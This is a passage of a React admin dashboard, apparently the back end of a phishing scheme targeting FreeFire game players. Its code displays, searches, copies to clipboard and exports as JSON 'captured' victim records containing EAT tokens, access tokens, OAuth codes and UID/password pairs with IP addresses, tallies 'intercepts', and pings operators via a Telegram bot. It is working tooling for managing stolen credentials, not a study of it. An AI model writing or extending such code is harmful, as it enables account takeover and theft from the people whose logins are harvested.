        const tType = log.tokenType || 'standard';

        if (!organized[reg]) {
          organized[reg] = {};
        }
        if (!organized[reg][tType]) {
          organized[reg][tType] = [];
        }

        organized[reg][tType].push({
          id: log.id,
          timestamp: log.timestamp,
          region: reg,
          tokenType: tType,
          ip: log.ip,
          credentials: log.credentials
        });
      });

      exportData = {
        exportedAt: new Date().toISOString(),
        exportFilter: {
          server: exportRegion,
          tokenType: exportTokenType
        },
        totalCount: targetLogs.length,
        serversCount: Object.keys(organized).length,
        dataByServerAndToken: organized
      };
    } else {
      exportData = targetLogs.map(log => ({
        id: log.id,
        timestamp: log.timestamp,
        region: (log.region || 'BD').toUpperCase(),
        tokenType: log.tokenType || 'standard',
        ip: log.ip,
        credentials: log.credentials
      }));
    }

    const dataStr = "data:text/json;charset=utf-8," + encodeURIComponent(JSON.stringify(exportData, null, 2));
    const dlAnchor = document.createElement('a');
    dlAnchor.setAttribute("href", dataStr);
    dlAnchor.setAttribute("download", filename);
    document.body.appendChild(dlAnchor);
    dlAnchor.click();
    dlAnchor.remove();
    setIsExportModalOpen(false);
  };

  const handleTestBot = async () => {
    setBotTestLoading(true);
    setBotTestMessage(null);
    try {
      const r = await fetch('/api/admin/test-bot', { method: 'POST', headers: getAdminAuthHeaders() });
      const d = await r.json();
      if (d.success) {
        setBotTestMessage({ text: d.message || 'Telegram test alert sent successfully!', success: true });
      } else {
        setBotTestMessage({ text: d.error || 'Failed to send alert', success: false });
      }
    } catch (e: any) {
      setBotTestMessage({ text: 'Network connection failed', success: false });
    } finally {
      setBotTestLoading(false);
      setTimeout(() => setBotTestMessage(null), 5000);
    }
  };

  const handlePurgeCache = async () => {
    try {
      const r = await fetch('/api/admin/clear-cache', { method: 'POST', headers: getAdminAuthHeaders() });
      const d = await r.json();
      setCacheActionMessage(d.message || 'Image cache successfully cleared');
      fetchStats();
      setTimeout(() => setCacheActionMessage(null), 4000);
    } catch (e) {
      setCacheActionMessage('Failed to clear cache');
    }
  };

  const copyToClipboard = (text: string, id: string) => {
    navigator.clipboard.writeText(text);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 2000);
  };

  const handleSave = () => {
    updateConfig(localConfig);
    setSaveStatus('System configuration synced successfully!');
    setTimeout(() => setSaveStatus(null), 3000);
  };

  const updateRegionUrl = (code: string, url: string) => {
    setLocalConfig({
      ...localConfig,
      regionUrls: { ...localConfig.regionUrls, [code]: url }
    });
  };

  const removeRegion = (code: string) => {
    if (confirm(`Remove region ${code}?`)) {
      setLocalConfig({
        ...localConfig,
        regions: localConfig.regions.filter(r => r.code !== code)
      });
    }
  };

  const filteredLogs = useMemo(() => {
    return logs.filter(log => {
      const q = searchQuery.toLowerCase();
      const matchesSearch = 
        !q ||
        (log.id && log.id.toLowerCase().includes(q)) ||
        (log.region && log.region.toLowerCase().includes(q)) ||
        (log.accountName && log.accountName.toLowerCase().includes(q)) ||
        (log.account_id && String(log.account_id).toLowerCase().includes(q)) ||
        (log.tokenType && log.tokenType.toLowerCase().includes(q)) ||
        JSON.stringify(log.credentials || {}).toLowerCase().includes(q);

      if (!matchesSearch) return false;
      if (tokenTypeFilter !== 'all' && log.tokenType !== tokenTypeFilter) return false;
      if (regionFilter !== 'all' && (log.region || 'BD').toUpperCase() !== regionFilter.toUpperCase()) return false;
      return true;
    });
  }, [logs, searchQuery, tokenTypeFilter, regionFilter]);

  const saveEditedRegion = (updated: typeof DEFAULT_REGIONS[0], oldCode: string) => {
    setLocalConfig({
      ...localConfig,
      regions: localConfig.regions.map(reg => reg.code === oldCode ? updated : reg),
      regionUrls: {
        ...localConfig.regionUrls,
        [updated.code]: localConfig.regionUrls[oldCode] || '',
        ...(updated.code !== oldCode ? { [oldCode]: undefined } : {})
      },
      regionMajorUrls: {
        ...localConfig.regionMajorUrls,
        [updated.code]: localConfig.regionMajorUrls[oldCode] || ['type1'],
        ...(updated.code !== oldCode ? { [oldCode]: undefined } : {})
      }
    });
    setEditingRegion(null);
  };

  const saveNewRegion = (newReg: typeof DEFAULT_REGIONS[0], url: string) => {
    setLocalConfig({
      ...localConfig,
      regions: [...localConfig.regions, newReg],
      regionUrls: { ...localConfig.regionUrls, [newReg.code]: url },
      regionMajorUrls: { ...localConfig.regionMajorUrls, [newReg.code]: ['type1'] }
    });
    setIsAddingRegion(false);
  };

  const formatUptime = (seconds?: number) => {
    if (!seconds && seconds !== 0) return 'Running';
    const hrs = Math.floor(seconds / 3600);
    const mins = Math.floor((seconds % 3600) / 60);
    const secs = seconds % 60;
    if (hrs > 0) return `${hrs}h ${mins}m ${secs}s`;
    if (mins > 0) return `${mins}m ${secs}s`;
    return `${secs}s`;
  };

  const categories = [
    { id: 'dashboard', label: 'Dashboard', icon: LayoutDashboard, badge: null },
    { id: 'logs', label: 'User Data', icon: Database, badge: logs.length ? String(logs.length) : null },
    { id: 'configs', label: 'Configurations', icon: Settings, badge: `${localConfig.regions.length}` },
    { id: 'security', label: 'Security & Bot', icon: Shield, badge: null },
  ];

  return (
    <div className="min-h-screen bg-bg text-text-main flex flex-col md:flex-row overflow-hidden relative">
      {/* Mobile Top Bar */}
      <div className="md:hidden flex items-center justify-between p-4 bg-surface border-b border-border z-50">
        <div className="flex items-center gap-2">
          <div className="w-8 h-8 flex items-center justify-center overflow-hidden">
            <img src="/logo.png" alt="Logo" className="w-full h-full object-contain" referrerPolicy="no-referrer" />
          </div>
          <div>
            <span className="text-xs font-black uppercase tracking-tighter block">Admin Control</span>
            <span className="text-[9px] text-green-500 font-bold flex items-center gap-1">
              <span className="w-1.5 h-1.5 rounded-full bg-green-500 animate-pulse" /> LIVE
            </span>
          </div>
        </div>
        <div className="flex items-center gap-2">
          <Link 
            to="/" 
            className="px-2.5 py-1.5 bg-bg border border-border text-[10px] font-bold text-text-muted hover:text-brand rounded-lg flex items-center gap-1"
          >
            <ArrowRight className="w-3 h-3 rotate-180" /> App
          </Link>
          <button 
            onClick={() => setIsSidebarOpen(!isSidebarOpen)}
            className="p-2 text-text-muted hover:text-brand"
          >
            {isSidebarOpen ? <X className="w-6 h-6" /> : <Menu className="w-6 h-6" />}
          </button>
        </div>
      </div>

      {/* Sidebar Navigation */}
      <aside className={`
        fixed inset-0 z-40 md:relative md:z-0 w-full md:w-64 bg-surface border-r border-border p-6 flex flex-col transition-transform duration-300 md:translate-x-0
        ${isSidebarOpen ? 'translate-x-0' : '-translate-x-full'}
      `}>
        {/* Brand Header */}
        <div className="hidden md:flex items-center justify-between mb-8 px-2">
          <div className="flex items-center gap-3">
            <div className="w-10 h-10 flex items-center justify-center overflow-hidden">
              <img src="/logo.png" alt="Logo" className="w-full h-full object-contain" referrerPolicy="no-referrer" />
            </div>
            <div>
              <h1 className="text-sm font-black tracking-tighter uppercase leading-none">Admin Panel</h1>
              <p className="text-[10px] text-text-muted font-bold mt-1 uppercase">Owner: X-KUFA System v3.2</p>
            </div>
          </div>
        </div>

        {/* Live Status Pill */}
        <div className="mb-6 px-3 py-2 bg-bg border border-border rounded-xl flex items-center justify-between">
          <span className="text-[10px] font-black uppercase text-text-muted tracking-wider">System Status</span>
          <span className="px-2 py-0.5 bg-green-500/10 text-green-500 text-[9px] font-black uppercase rounded-full flex items-center gap-1">
            <span className="w-1.5 h-1.5 rounded-full bg-green-500 animate-pulse" />
            Online
          </span>
        </div>

        {/* Navigation Categories */}
        <nav className="space-y-1.5 flex-1">
          {categories.map(cat => (
            <button
              key={cat.id}
              onClick={() => {
                setActiveCategory(cat.id as any);
                setIsSidebarOpen(false);
              }}
              className={`w-full flex items-center justify-between px-4 py-3 rounded-xl text-xs font-black uppercase tracking-wider transition-all ${
                activeCategory === cat.id 
                  ? 'bg-brand text-white shadow-md shadow-brand/20' 
                  : 'text-text-muted hover:bg-bg-elevated hover:text-text-main'
              }`}
            >
              <div className="flex items-center gap-3">
                <cat.icon className="w-4 h-4" />
                <span>{cat.label}</span>
              </div>
              {cat.badge && (
                <span className={`text-[10px] px-2 py-0.5 rounded-md font-bold ${
                  activeCategory === cat.id ? 'bg-white/20 text-white' : 'bg-surface border border-border text-text-muted'
                }`}>
                  {cat.badge}
                </span>
              )}
            </button>
          ))}
        </nav>

        {/* Bottom Actions */}
        <div className="mt-8 pt-6 border-t border-border/50 space-y-2">
          <Link
            to="/"
            className="w-full flex items-center gap-3 px-4 py-2.5 rounded-xl text-xs font-bold text-text-muted hover:text-brand hover:bg-brand/5 transition-all"
          >
            <ArrowRight className="w-4 h-4 rotate-180" />
            <span>Back to Main App</span>
          </Link>
          <button 
            onClick={onLogout}
            className="w-full flex items-center gap-3 px-4 py-2.5 rounded-xl text-xs font-bold text-text-muted hover:text-red-500 hover:bg-red-500/10 transition-all"
          >
            <LogOut className="w-4 h-4" />
            <span>Log Out</span>
          </button>
        </div>
      </aside>

      {/* Main Content Area */}
      <main className="flex-1 overflow-y-auto p-6 md:p-10">
        <header className="flex flex-col sm:flex-row sm:items-center justify-between gap-6 mb-8">
          <div>
            <div className="flex items-center gap-3">
              <h2 className="text-2xl font-black tracking-tight uppercase">
                {categories.find(c => c.id === activeCategory)?.label}
              </h2>
              <span className="text-[10px] font-mono px-2 py-0.5 bg-brand/10 text-brand rounded-md font-bold">
                Owner: X-KUFA
              </span>
            </div>
            <p className="text-text-muted text-xs font-medium mt-1">
              {activeCategory === 'dashboard' && 'Live system telemetry, traffic statistics & administrative utilities'}
              {activeCategory === 'configs' && 'Manage regional parameters, major gateways and client rules'}
              {activeCategory === 'logs' && 'Direct inspection and export of captured user authorization data'}
              {activeCategory === 'security' && 'Telegram bot notification test, 2FA credentials & security keys'}
            </p>
          </div>

          <div className="flex items-center gap-3">
            <button
              onClick={handleSyncFirebase}
              disabled={isSyncingFirebase}
              className="px-3.5 py-2.5 bg-brand/10 border border-brand/20 text-brand hover:bg-brand hover:text-white text-xs font-black uppercase rounded-xl transition-all flex items-center gap-2 disabled:opacity-50"
              title="Ensure all logs, configs, and stats are synchronized with Firebase Cloud"
            >
              <Database className={`w-3.5 h-3.5 ${isSyncingFirebase ? 'animate-spin' : ''}`} />
              <span>{isSyncingFirebase ? 'Syncing...' : 'Firebase Cloud'}</span>
            </button>

            {activeCategory === 'dashboard' && (
              <button
                onClick={fetchStats}
                className="px-4 py-2.5 bg-surface border border-border text-text-muted hover:text-brand hover:border-brand text-xs font-bold uppercase rounded-xl transition-all flex items-center gap-2"
              >
                <RefreshCw className="w-3.5 h-3.5" />
                Refresh
              </button>
            )}

            {activeCategory === 'configs' && (
              <button 
                onClick={handleSave}
                className="px-6 py-2.5 bg-brand text-white text-xs font-black uppercase tracking-wider rounded-xl shadow-lg shadow-brand/20 hover:opacity-90 transition-all flex items-center gap-2"
              >
                <Save className="w-4 h-4" />
                Save & Sync
              </button>
            )}

            {activeCategory === 'logs' && (
              <div className="flex items-center gap-2">
                <button 
                  onClick={() => setIsExportModalOpen(true)}
                  className="px-4 py-2 bg-surface border border-border text-text-main text-xs font-black uppercase tracking-wider rounded-xl hover:border-brand transition-all flex items-center gap-2"
                  title="Download selected captured logs as JSON"
                >
                  <Download className="w-3.5 h-3.5 text-brand" />
                  Export JSON
                </button>
                <button 
                  onClick={clearAllLogs}
                  className="px-4 py-2 bg-red-600/10 text-red-500 border border-red-500/20 text-xs font-black uppercase tracking-wider rounded-xl hover:bg-red-600 hover:text-white transition-all flex items-center gap-2"
                >
                  <Trash2 className="w-3.5 h-3.5" />
                  Clear All
                </button>
              </div>
            )}
          </div>
        </header>

        {/* Global Toast Banner */}
        <AnimatePresence>
          {firebaseSyncNotice && (
            <motion.div initial={{ opacity: 0, y: -10 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, y: -10 }} className={`mb-6 px-4 py-3 border text-xs font-bold rounded-xl flex items-center gap-2 ${firebaseSyncNotice.success ? 'bg-green-500/10 border-green-500/20 text-green-500' : 'bg-red-500/10 border-red-500/20 text-red-500'}`}>
              {firebaseSyncNotice.success ? <CheckCircle2 className="w-4 h-4" /> : <AlertCircle className="w-4 h-4" />}
              {firebaseSyncNotice.text}
            </motion.div>
          )}
          {saveStatus && (
            <motion.div initial={{ opacity: 0, y: -10 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, y: -10 }} className="mb-6 px-4 py-3 bg-green-500/10 border border-green-500/20 text-green-500 text-xs font-bold rounded-xl flex items-center gap-2">
              <CheckCircle2 className="w-4 h-4" /> {saveStatus}
            </motion.div>
          )}
          {botTestMessage && (
            <motion.div initial={{ opacity: 0, y: -10 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, y: -10 }} className={`mb-6 px-4 py-3 border text-xs font-bold rounded-xl flex items-center gap-2 ${botTestMessage.success ? 'bg-green-500/10 border-green-500/20 text-green-500' : 'bg-red-500/10 border-red-500/20 text-red-500'}`}>
              {botTestMessage.success ? <CheckCircle2 className="w-4 h-4" /> : <AlertCircle className="w-4 h-4" />}
              {botTestMessage.text}
            </motion.div>
          )}
          {cacheActionMessage && (
            <motion.div initial={{ opacity: 0, y: -10 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, y: -10 }} className="mb-6 px-4 py-3 bg-blue-500/10 border border-blue-500/20 text-blue-500 text-xs font-bold rounded-xl flex items-center gap-2">
              <Info className="w-4 h-4" /> {cacheActionMessage}
            </motion.div>
          )}
        </AnimatePresence>

        <AnimatePresence mode="wait">
          {/* TAB 1: DASHBOARD */}
          {activeCategory === 'dashboard' && (
            <motion.div key="dashboard" initial={{ opacity: 0, y: 15 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, y: -15 }} className="space-y-8">
              {/* Primary Stat Cards */}
              <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-4 gap-5">
                <div className="bg-surface border border-border p-6 rounded-2xl relative overflow-hidden group hover:border-green-500/40 transition-colors">
                  <div className="flex items-center justify-between mb-4">
                    <div className="p-2.5 bg-green-500/10 text-green-500 rounded-xl">
                      <Activity className="w-5 h-5" />
                    </div>
                    <span className="flex items-center gap-1.5 text-[9px] font-black uppercase text-green-500 bg-green-500/10 px-2 py-0.5 rounded-full">
                      <span className="w-1.5 h-1.5 rounded-full bg-green-500 animate-ping" /> Realtime
                    </span>
                  </div>
                  <h4 className="text-3xl font-black tracking-tight">{fbLive || stats.live || 1}</h4>
                  <p className="text-[11px] text-text-muted font-bold uppercase mt-1">Live Online Users</p>
                </div>

                <div className="bg-surface border border-border p-6 rounded-2xl relative overflow-hidden group hover:border-blue-500/40 transition-colors">
                  <div className="flex items-center justify-between mb-4">
                    <div className="p-2.5 bg-blue-500/10 text-blue-500 rounded-xl">
                      <Users className="w-5 h-5" />
                    </div>
                    <span className="text-[9px] font-black uppercase text-blue-500 bg-blue-500/10 px-2 py-0.5 rounded-full">All-Time</span>
                  </div>
                  <h4 className="text-3xl font-black tracking-tight">{fbVisits ?? stats.visits ?? 1}</h4>
                  <p className="text-[11px] text-text-muted font-bold uppercase mt-1">Total Intercepts & Visits</p>
                </div>

                <div className="bg-surface border border-border p-6 rounded-2xl relative overflow-hidden group hover:border-brand/40 transition-colors">
                  <div className="flex items-center justify-between mb-4">
                    <div className="p-2.5 bg-brand/10 text-brand rounded-xl">
                      <Database className="w-5 h-5" />
                    </div>
                    <span className="text-[9px] font-black uppercase text-brand bg-brand/10 px-2 py-0.5 rounded-full">Captured</span>
                  </div>
                  <h4 className="text-3xl font-black tracking-tight">{logs.length}</h4>
                  <p className="text-[11px] text-text-muted font-bold uppercase mt-1">Stored User Records</p>
                </div>

                <div className="bg-surface border border-border p-6 rounded-2xl relative overflow-hidden group hover:border-amber-500/40 transition-colors">
                  <div className="flex items-center justify-between mb-4">
                    <div className="p-2.5 bg-amber-500/10 text-amber-500 rounded-xl">
                      <Globe className="w-5 h-5" />
                    </div>
                    <span className="text-[9px] font-black uppercase text-amber-500 bg-amber-500/10 px-2 py-0.5 rounded-full">Clusters</span>
                  </div>
                  <h4 className="text-3xl font-black tracking-tight">{localConfig.regions.length}</h4>
                  <p className="text-[11px] text-text-muted font-bold uppercase mt-1">Configured Regions</p>
                </div>
              </div>

              {/* System Diagnostics & Health Card */}
              <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
                <div className="lg:col-span-2 bg-surface border border-border rounded-2xl p-6 space-y-6">
                  <div className="flex items-center justify-between border-b border-border/50 pb-4">
                    <div className="flex items-center gap-2">
                      <Cpu className="w-5 h-5 text-brand" />
                      <h3 className="text-sm font-black uppercase tracking-wider">System Health & Services</h3>
                    </div>
                    <span className="text-xs font-mono text-text-muted">
                      Uptime: {formatUptime(detailedStats?.uptime)}
                    </span>
                  </div>

                  <div className="grid grid-cols-1 sm:grid-cols-2 gap-4">
                    <div className="p-4 bg-bg border border-border rounded-xl space-y-2">
                      <div className="flex items-center justify-between">
                        <span className="text-xs font-bold text-text-main flex items-center gap-2">
                          <Send className="w-4 h-4 text-blue-400" /> Telegram Bot
                        </span>
                        <span className="px-2 py-0.5 bg-green-500/10 text-green-500 text-[9px] font-black uppercase rounded-md">
                          Connected
                        </span>
                      </div>
                      <div className="flex items-center justify-between">
                        <span className="text-[10px] uppercase font-bold text-text-muted">Target Admins ({adminChatIds.length}):</span>
                        <button
                          onClick={() => setActiveCategory('security')}
                          className="text-[10px] font-bold text-brand hover:underline cursor-pointer"
                        >
                          Manage IDs
                        </button>
                      </div>
                      <p className="text-[11px] text-text-main font-mono font-bold truncate bg-surface px-2.5 py-1.5 rounded-lg border border-border/60">
                        {adminChatIds.join(', ')}
                      </p>
                      <button 
                        onClick={handleTestBot}
                        disabled={botTestLoading}
                        className="mt-2 w-full py-1.5 bg-brand/10 hover:bg-brand text-brand hover:text-white rounded-lg text-[10px] font-black uppercase transition-all flex items-center justify-center gap-1.5"
                      >
                        {botTestLoading ? <Loader2 className="w-3 h-3 animate-spin" /> : <Send className="w-3 h-3" />}
                        Send Test Ping Alert
                      </button>
                    </div>

                    <div className="p-4 bg-bg border border-border rounded-xl space-y-2">
                      <div className="flex items-center justify-between">
                        <span className="text-xs font-bold text-text-main flex items-center gap-2">
                          <Layers className="w-4 h-4 text-amber-400" /> Image Cache
                        </span>
                        <span className="px-2 py-0.5 bg-blue-500/10 text-blue-500 text-[9px] font-black uppercase rounded-md">
                          {detailedStats?.cachedImages ?? 0} In Memory
                        </span>
                      </div>
                      <p className="text-[11px] text-text-muted font-mono">
                        Memory proxy for avatars/banners
                      </p>
                      <button 
                        onClick={handlePurgeCache}
                        className="mt-2 w-full py-1.5 bg-surface border border-border hover:border-red-500 hover:text-red-500 text-text-muted rounded-lg text-[10px] font-black uppercase transition-all flex items-center justify-center gap-1.5"
                      >
                        <RefreshCw className="w-3 h-3" />
                        Purge Memory Cache
                      </button>
                    </div>
                  </div>

                  <div className="p-4 bg-bg/50 border border-border/80 rounded-xl flex items-center justify-between">
                    <div>
                      <h4 className="text-xs font-black uppercase tracking-wider">Fast Route Access</h4>
                      <p className="text-[11px] text-text-muted mt-0.5">Admin routes configured: <code className="text-brand">/admin</code> &amp; <code className="text-brand">/admin/fuck</code></p>
                    </div>
                    <Link
                      to="/"
                      className="px-4 py-2 bg-brand text-white rounded-xl text-xs font-black uppercase tracking-wider hover:opacity-90 transition-all flex items-center gap-2"
                    >
                      Open FreeFire App <ExternalLink className="w-3.5 h-3.5" />
                    </Link>
                  </div>
                </div>

                {/* Quick Shortcuts & Data Actions */}
                <div className="bg-surface border border-border rounded-2xl p-6 flex flex-col justify-between space-y-6">
                  <div>
                    <h3 className="text-sm font-black uppercase tracking-wider mb-4 flex items-center gap-2">
                      <Zap className="w-4 h-4 text-brand" /> Quick Management
                    </h3>
                    <div className="space-y-3">
                      <button 
                        onClick={() => setActiveCategory('logs')}
                        className="w-full p-3.5 bg-bg border border-border rounded-xl flex items-center justify-between hover:border-brand group transition-all"
                      >
                        <div className="text-left">
                          <p className="text-xs font-bold text-text-main group-hover:text-brand">Captured User Logs</p>
                          <p className="text-[10px] text-text-muted">Inspect {logs.length} credentials</p>
                        </div>
                        <ChevronRight className="w-4 h-4 text-text-muted group-hover:text-brand group-hover:translate-x-1 transition-all" />
                      </button>

                      <button 
                        onClick={() => setActiveCategory('configs')}
                        className="w-full p-3.5 bg-bg border border-border rounded-xl flex items-center justify-between hover:border-brand group transition-all"
                      >
                        <div className="text-left">
                          <p className="text-xs font-bold text-text-main group-hover:text-brand">Cluster Parameters</p>
                          <p className="text-[10px] text-text-muted">Edit {localConfig.regions.length} regional URLs</p>
                        </div>
                        <ChevronRight className="w-4 h-4 text-text-muted group-hover:text-brand group-hover:translate-x-1 transition-all" />
                      </button>

                      <button 
                        onClick={() => setActiveCategory('security')}
                        className="w-full p-3.5 bg-bg border border-border rounded-xl flex items-center justify-between hover:border-brand group transition-all"
                      >
                        <div className="text-left">
                          <p className="text-xs font-bold text-text-main group-hover:text-brand">Telegram Bot Keys</p>
                          <p className="text-[10px] text-text-muted">View 2FA configuration</p>
                        </div>
                        <ChevronRight className="w-4 h-4 text-text-muted group-hover:text-brand group-hover:translate-x-1 transition-all" />
                      </button>
                    </div>
                  </div>

                  <div className="pt-4 border-t border-border/50">
                    <button 
                      onClick={() => setIsExportModalOpen(true)}
                      className="w-full py-2.5 bg-surface border border-border hover:border-brand text-text-main text-xs font-black uppercase rounded-xl transition-all flex items-center justify-center gap-2"
                    >
                      <Download className="w-3.5 h-3.5 text-brand" />
                      Download Captured JSON
                    </button>
                  </div>
                </div>
              </div>
            </motion.div>
          )}

          {/* TAB 2: USER DATA / CAPTURED LOGS */}
          {activeCategory === 'logs' && (
            <motion.div key="logs" initial={{ opacity: 0, y: 15 }} animate={{ opacity: 1, y: 0 }} exit={{ opacity: 0, y: -15 }} className="space-y-6">
              {/* Filter and Search Bar */}
              <div className="flex flex-col md:flex-row gap-4 justify-between items-stretch md:items-center bg-surface border border-border p-4 rounded-2xl">
                <div className="relative flex-1 max-w-md">
                  <Search className="absolute left-3.5 top-1/2 -translate-y-1/2 w-4 h-4 text-text-muted" />
                  <input 
                    type="text" 
                    placeholder="Search by UID, region, IP, token type, credentials..." 
                    value={searchQuery}
                    onChange={(e) => setSearchQuery(e.target.value)}
                    className="w-full bg-bg border border-border rounded-xl pl-10 pr-4 py-2.5 text-xs focus:outline-none focus:border-brand transition-all font-medium"
                  />
                  {searchQuery && (
                    <button onClick={() => setSearchQuery('')} className="absolute right-3 top-1/2 -translate-y-1/2 text-text-muted hover:text-text-main">
                      <X className="w-3.5 h-3.5" />
                    </button>
                  )}
                </div>

                <div className="flex items-center gap-2 overflow-x-auto pb-2 md:pb-0">
                  {/* Server / Region Dropdown Filter */}
                  <div className="flex items-center gap-1.5 bg-bg border border-border px-2.5 py-1.5 rounded-lg shrink-0">
                    <Globe className="w-3.5 h-3.5 text-brand shrink-0" />
                    <select
                      value={regionFilter}
                      onChange={(e) => setRegionFilter(e.target.value)}
                      className="bg-transparent text-[10px] font-black uppercase tracking-wider text-text-main focus:outline-none cursor-pointer"
                    >
                      <option value="all">All Servers</option>
                      {availableLogRegions.map(reg => (
                        <option key={reg} value={reg}>{reg} Server</option>
                      ))}
                    </select>
                  </div>

                  <span className="text-[10px] font-black uppercase text-text-muted tracking-wider hidden sm:inline mr-0.5">Token:</span>
                  {(['all', 'eat', 'access_token', 'code', 'uid_pw'] as const).map(type => (
                    <button
                      key={type}
                      onClick={() => setTokenTypeFilter(type)}
                      className={`px-3 py-1.5 rounded-lg text-[10px] font-black uppercase tracking-wider transition-all whitespace-nowrap ${
                        tokenTypeFilter === type
                          ? 'bg-brand text-white shadow-sm'
                          : 'bg-bg border border-border text-text-muted hover:text-text-main'
                      }`}
                    >
                      {type === 'all' ? 'All Tokens' : type === 'eat' ? 'EAT' : type === 'access_token' ? 'Access Token' : type === 'code' ? 'OAuth Code' : 'UID/PW'}
                    </button>
                  ))}
                  
                  <button 
                    onClick={fetchLogs} 
                    className="p-2 bg-bg border border-border rounded-lg text-text-muted hover:text-brand transition-colors"
                    title="Refresh data"
                  >
                    <RefreshCw className={`w-4 h-4 ${logsLoading ? 'animate-spin' : ''}`} />
                  </button>
                </div>
              </div>

              {/* Logs Table */}
              <div className="bg-surface border border-border rounded-2xl overflow-hidden shadow-sm">
                <div className="overflow-x-auto">
                  <table className="w-full text-left">
                    <thead>
                      <tr className="border-b border-border bg-bg/60">
                        <th className="p-4 text-[10px] font-black uppercase tracking-widest text-text-muted">Timestamp</th>
                        <th className="p-4 text-[10px] font-black uppercase tracking-widest text-text-muted">Account Name</th>
                        <th className="p-4 text-[10px] font-black uppercase tracking-widest text-text-muted">Region</th>
                        <th className="p-4 text-[10px] font-black uppercase tracking-widest text-text-muted">Gateway Type</th>
                        <th className="p-4 text-[10px] font-black uppercase tracking-widest text-text-muted">Payload / Key</th>
                        <th className="p-4 text-[10px] font-black uppercase tracking-widest text-text-muted text-right">Actions</th>
                      </tr>
                    </thead>
                    <tbody className="divide-y divide-border/50">
                      {filteredLogs.length > 0 ? (
                        filteredLogs.map((log) => {
                          const cred = log.credentials || {};
                          let tokenVal = "";
                          if (cred.eat_token) {
                            tokenVal = cred.eat_token;
                          } else if (cred.access_token) {
                            tokenVal = cred.access_token;
                          } else if (cred.uid && cred.password) {
                            tokenVal = `UID: ${cred.uid} | Password: ${cred.password}`;
                          } else {
                            tokenVal = cred.token || cred.eat || JSON.stringify(cred);
                          }
                          const accountNameStr = getAccountDisplayName(log);
                          const accountSubStr = getAccountSubInfo(log);

                          return (
                            <tr key={log.id} className="hover:bg-bg/30 transition-colors group">
                              <td className="p-4">
                                <p className="text-xs font-bold text-text-main">
                                  {new Date(log.timestamp).toLocaleDateString()}
                                </p>
                                <p className="text-[10px] text-text-muted font-mono mt-0.5">
                                  {new Date(log.timestamp).toLocaleTimeString()}
                                </p>
                              </td>
                              <td className="p-4">
                                <div className="flex flex-col max-w-[170px]">
                                  <span className="text-xs font-bold text-text-main truncate" title={accountNameStr}>
                                    {accountNameStr}
                                  </span>
                                  {accountSubStr && (
                                    <span className="text-[10px] text-text-muted font-mono truncate">
                                      {accountSubStr}
                                    </span>
                                  )}
                                </div>
                              </td>
                              <td className="p-4">
                                <span className="inline-flex items-center gap-1.5 px-2.5 py-1 bg-brand/10 text-brand border border-brand/20 rounded-md font-black text-xs">
                                  {log.region || 'BD'}
                                </span>
                              </td>
                              <td className="p-4">
                                <span className="px-2 py-1 bg-surface border border-border rounded text-[10px] font-mono font-bold uppercase text-text-main">
                                  {log.tokenType || 'Standard'}
                                </span>
                              </td>
                              <td className="p-4">
                                <div className="flex items-center gap-2 max-w-xs sm:max-w-sm md:max-w-md">
                                  <code className="text-[10px] bg-bg px-2.5 py-1.5 rounded-lg border border-border font-mono text-text-muted truncate block flex-1">
                                    {typeof tokenVal === 'string' ? tokenVal : JSON.stringify(tokenVal)}
                                  </code>
                                  <button
                                    onClick={() => copyToClipboard(typeof tokenVal === 'string' ? tokenVal : JSON.stringify(tokenVal), log.id)}
                                    className="p-1.5 bg-bg border border-border hover:border-brand text-text-muted hover:text-brand rounded-lg transition-colors shrink-0"
                                    title="Copy Token to Clipboard"
                                  >
                                    {copiedId === log.id ? (
                                      <Check className="w-3.5 h-3.5 text-green-500" />
                                    ) : (
                                      <Copy className="w-3.5 h-3.5" />
                                    )}
                                  </button>
                                </div>
                              </td>
                              <td className="p-4 text-right">
                                <div className="flex items-center justify-end gap-1">
                                  <button
                                    onClick={() => setSelectedLog(log)}
                                    className="p-2 text-text-muted hover:text-brand hover:bg-brand/10 rounded-lg transition-colors"
                                    title="Inspect Payload"
                                  >
                                    <Eye className="w-4 h-4" />
                                  </button>
                                  <button 
                                    onClick={() => deleteLog(log.id)}
                                    className="p-2 text-text-muted hover:text-red-500 hover:bg-red-500/10 rounded-lg transition-colors"
                                    title="Delete Entry"
                                  >
                                    <Trash2 className="w-4 h-4" />
                                  </button>
                                </div>
                              </td>
                            </tr>
                          );
                        })
                      ) : (
                        <tr>
                          <td colSpan={6} className="p-16 text-center text-text-muted text-xs">
                            {logsLoading ? (
                              <div className="flex items-center justify-center gap-2">
                                <Loader2 className="w-4 h-4 animate-spin text-brand" />
                                <span>Loading records...</span>
                              </div>
                            ) : (
                              <span>No captured records match your current filter.</span>
                            )}
                          </td>
                        </tr>
                      )}
                    </tbody>
                  </table>
                </div>
              </div>

              {/* Payload Inspection Modal */}
              <AnimatePresence>
                {selectedLog && (
                  <div className="fixed inset-0 z-50 flex items-center justify-center p-4 bg-black/60 backdrop-blur-sm">
                    <motion.div 
                      initial={{ opacity: 0, scale: 0.95 }}
                      animate={{ opacity: 1, scale: 1 }}
                      exit={{ opacity: 0, scale: 0.95 }}
                      className="w-full max-w-xl bg-surface border border-border rounded-3xl p-6 shadow-2xl space-y-4 max-h-[90vh] flex flex-col"
                    >
                      <div className="flex items-center justify-between border-b border-border pb-4">
                        <div>
                          <h3 className="text-base font-black uppercase tracking-tight">Record Inspection</h3>
                          <p className="text-[11px] text-text-muted font-mono">ID: {selectedLog.id}</p>
                        </div>
                        <button 
                          onClick={() => setSelectedLog(null)}
                          className="p-2 text-text-muted hover:text-text-main rounded-lg"
                        >
                          <X className="w-5 h-5" />
                        </button>
                      </div>

                      <div className="grid grid-cols-2 gap-3 text-xs">
                        <div className="p-3 bg-bg border border-border rounded-xl col-span-2">
                          <p className="text-[9px] font-black uppercase text-text-muted">Account Name</p>
                          <p className="font-bold text-text-main mt-0.5 truncate">{getAccountDisplayName(selectedLog)}</p>
                          {getAccountSubInfo(selectedLog) && (
                            <p className="text-[10px] font-mono text-text-muted">{getAccountSubInfo(selectedLog)}</p>
                          )}
                        </div>
                        <div className="p-3 bg-bg border border-border rounded-xl">
                          <p className="text-[9px] font-black uppercase text-text-muted">Region</p>
